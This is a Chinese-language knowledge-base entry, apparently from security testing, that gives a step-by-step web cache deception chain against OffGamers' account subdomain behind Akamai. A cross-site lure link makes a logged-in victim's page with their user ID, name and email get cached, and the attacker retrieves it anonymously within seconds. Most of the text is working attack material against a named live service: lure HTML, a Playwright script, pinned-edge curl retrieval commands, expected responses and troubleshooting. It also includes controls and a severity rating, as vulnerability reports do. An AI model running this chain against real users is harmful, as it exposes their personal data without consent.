# OffGamers account 子域 WCD-PII 投递链（跨站一次点击 → Akamai 缓存 → 异 /64 匿名取回）

## 适用面 / 结论
- 目标前置 **Akamai**（响应带 `server-timing: cdn-cache; desc=MISS|HIT`）。
- 边缘规则：**URL 以 `.js`（同机制也吃 `.css`）结尾即缓存**，覆盖源站 `Cache-Control: no-cache, no-store, must-revalidate`。
- 缓存键 = 归一化 URL，**不含 Cookie**（值/存在性都不算，无 `Vary: Cookie`）。
- 会话 Cookie `OGMAUTHV1` 为 **host-only / path=/ / HttpOnly / Secure / 服务端不下发 SameSite** → Chrome 默认 Lax 下，**跨站顶级 GET 导航仍会发送**。
- 结果：已登录受害者点一条普通链接，源站返回 **登录态 404 页（21KB 级，含 User ID/姓名/邮箱）** 并被边缘缓存；攻击者从**另一 IPv6 /64、无 Cookie** 在 **≲5s** 内取回同一 PII。
- 边界：TTL ≲5s、必须同一 Akamai 边缘节点（同 PoP）、**首写者 inwin**（匿名先占槽会挡掉 PII 副本）。因此是「**每受害者一次点击、按 URL 一对一短窗口取回**」，**不可批量导出**。泄露字段仅 **User ID / 姓名 / 邮箱**，不含手机号、口令、订单、资金。

> 底层缓存原语（任意动态路径 + .js/.css 后缀、Cookie 不进缓存键、跨客户端回放 CSRF token）已在 kb `akamai-static-extension-cache-cookie-unkeyed-csrf-token-repl`（id 35052）沉淀，当时结论是「未取得登录会话，PII 级泄露未证实」。本条补的正是这个缺口：真实 Chromium + 已登录会话 + 匿名取回的完整投递链。

## 前置条件（缺一即不成立）
1. 受害者已在 `account.<target>` 登录；会话 Cookie 为 host-only、**无 SameSite 属性**（有 `SameSite=Strict` 则跨站导航不发送；`Lax` 只放行顶级 GET 导航，正好被本链利用）。
2. 能把一条指向 `https://account.<target>/profile.<随机>.js` 的链接投递给受害者（任意站点/钓鱼页即可，**不需要控制目标子域**）。
3. 取回端与受害者落在**同一 Akamai 边缘节点（同 PoP）**，且在点击后 **约 5 秒内**发起匿名请求。
4. 攻击者**不得预先请求该 URL**（匿名首写者会占住缓存槽，返回无 PII 的 14495B）。
5. 全程 `--noproxy '*'`；有系统代理时 server-timing 与源地址选择全部失真。

### 先确认 Cookie 属性（0 步）
```bash
curl -sk -6 --noproxy '*' -D - -o /dev/null 'https://account.<target>/sso/login' | grep -i '^set-cookie'
# 关注 OGMAUTHV1: path=/; Secure; HttpOnly  —— 没有 SameSite= 字样即为可利用前提
```

## 复现步骤

### 1) 受害者侧：跨站顶级链接点击（真实浏览器）
任意第三方页面：
```html
<!-- http://127.0.0.1:<port>/lure.html -->
<a id="go" href="https://account.<target>/profile.zzqA<8位随机>.js">Read more</a>
```
**关键：每次投递必须用新的随机 URL，不能复用**（缓存对象按 URL 唯一，且用完即被驱逐）。

Playwright 要点：
```python
ctx = br.new_context(ignore_https_errors=True, user_agent=UA)
ctx.add_cookies([
    {"name":"OGMAUTHV1","value":"<受害者会话>","domain":"account.<target>","path":"/","secure":True,"httpOnly":True},
    {"name":"sa[dc]","value":"<设备信任cookie>","domain":".account.<target>","path":"/","secure":True,"httpOnly":True},
])
page.goto("http://127.0.0.1:<port>/lure.html", wait_until="domcontentloaded")
page.click("#go")   # 真实顶级导航，不是 <img>/fetch
```
预期请求头（这是判据的核心，不是可选说明）：
```
GET /profile.zzqA3922fcdb.js HTTP/2
Host: account.<target>
Cookie: OGMAUTHV1=<受害者会话>; sa[dc]=<设备信任>
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: navigate
Sec-Fetch-Dest: document
```
预期响应：
```
HTTP/2 404
content-length: 21228            # 本环境值，随 PII 长度浮动，判据用 PII 计数
server-timing: cdn-cache; desc=MISS; edge;dur=79; origin;dur=482
cache-control: no-cache, no-store, must-revalidate
body: "User ID: <UID>" ×3、<姓名> ×2、<邮箱> ×1
```

### 2) 攻击者侧：另一 IPv6 /64 无 Cookie 立即取回
```bash
# 取边缘 AAAA 并钉住，避免解析到别的节点
dig +short AAAA account.<target>
curl -sS -6 --interface <另一/64的地址> --noproxy '*' \
  --resolve account.<target>:443:[<边缘AAAA>] \
  -A "<Chrome UA>" -D retr.hdr -o retr.body \
  "https://account.<target>/profile.zzqA3922fcdb.js"
```
预期（与受害者侧逐字节一致）：
```
HTTP/2 404
content-length: 21228
server-timing: cdn-cache; desc=HIT; edge;dur=1
sha256(retr.body) == 受害者侧 body sha256
body 含同一 "User ID: <UID>" ×3
```
> 时间窗实测：点击后 0.06s 取回即 HIT；**+5s 再取已 MISS/14495B**，说明对象被驱逐。不要在 >5s 后再下结论。

### 3) 三个必做对照（缺一即可能误报）
| 对照 | 期望 | 说明 |
|---|---|---|
| 匿名全新同形 URL | 404 / 14495B / 0 PII | 应用匿名 404 页基线；**不是**漏洞页 |
| 匿名先请求 URL，再让已登录浏览器导航 | 浏览器侧 404 / 14495B / desc=HIT / 0 PII | 首写者 inwin，匿名可占槽挡住 PII 副本 |
| 已认证但浏览器不发送 Cookie（如 Strict 对照/子资源） | 14495B / 0 PII | 证明 PII 只来自带认证 Cookie 的请求 |

## 判据（同时成立才算成立）
1. 浏览器请求头**实值**含 `OGMAUTHV1`，且 `Sec-Fetch-Site: cross-site` + `Sec-Fetch-Mode: navigate`；
2. 源侧 `desc=MISS`，匿名侧同 URL `desc=HIT`，且两侧 **sha256 一致**；
3. 匿名侧 body 中的 PII 计数与源侧一致（User ID 出现次数、姓名、邮箱）；
4. 阴性对照恒为 14495B / 0 PII。

## 失败时的常见原因
- **浏览器没发 Cookie**：Cookie 被下发为 `SameSite=Strict`，或用的是子资源（`<img>`/fetch）而非顶级导航；Lax 只对顶级 GET 放行。
- **匿名侧 MISS**：跨了 PoP；IPv4 与 IPv6 缓存不共享；超过 ~5s；URL 与受害者侧不完全一致（协议/主机名/路径大小写/随机段）。
- **恒 14495B**：该 URL 已被匿名请求占槽（首写者 inwin），或对象已被驱逐 → 换新随机 URL 重来。
- **server-timing 缺失/异常**：走了系统代理或透明代理；务必 `--noproxy '*'`，浏览器 `--no-proxy-server`。
- **只拿到 200 壳**：入口不是动态 404 页；换 `/profile.<rand>.js`、`/sso/login/<rand>.css` 这类确定回源的路由。

## 影响与定级
- 非预期读取已登录用户的 **User ID / 姓名 / 邮箱**，无需受害者交互之外任何条件；但**不能批量**、不能读订单/资金/口令。
- 定级 high（info-expose）；利用面是「一次点击、单受害者、短窗口」，报告时不要写成全量导出。

## 本环境实测片段（脱敏）
```
源侧:  404 / 21228B / desc=MISS / edge;dur=79 / origin;dur=482
匿名侧: 404 / 21228B / desc=HIT  / edge;dur=1  / sha256=8300d1eb…76e（与源侧一致）
+5s:   404 / 14495B / desc=MISS / 0 PII
预占槽: 匿名先写 → 已认证浏览器 404 / 14495B / desc=HIT / 0 PII
```